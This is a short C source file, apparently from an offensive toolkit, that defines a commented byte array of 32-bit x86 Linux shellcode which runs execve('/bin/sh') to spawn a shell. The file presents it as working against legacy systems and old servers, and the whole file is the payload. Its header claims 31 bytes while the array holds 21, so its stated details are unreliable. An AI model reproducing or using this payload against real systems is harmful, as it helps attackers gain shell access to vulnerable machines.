/*
 * x86 (32-bit) execve("/bin/sh") shellcode
 * 31 bytes — works on Linux x86 (legacy systems, old servers)
 */
#include "../include/leviathan.h"

const u8 payload_x86[] = {
    /* xor ecx, ecx */
    0x31, 0xC9,
    /* xor edx, edx */
    0x31, 0xD2,
    /* push edx (null terminator) */
    0x52,
    /* push 0x68732F6E ("n/sh") */
    0x68, 0x6E, 0x2F, 0x73, 0x68,
    /* push 0x69622F2F ("//bi") */
    0x68, 0x2F, 0x2F, 0x62, 0x69,
    /* mov ebx, esp (pointer to "//bin/sh") */
    0x89, 0xE3,
    /* mov al, 11 (execve syscall) */
    0xB0, 0x0B,
    /* int 0x80 */
    0xCD, 0x80
};
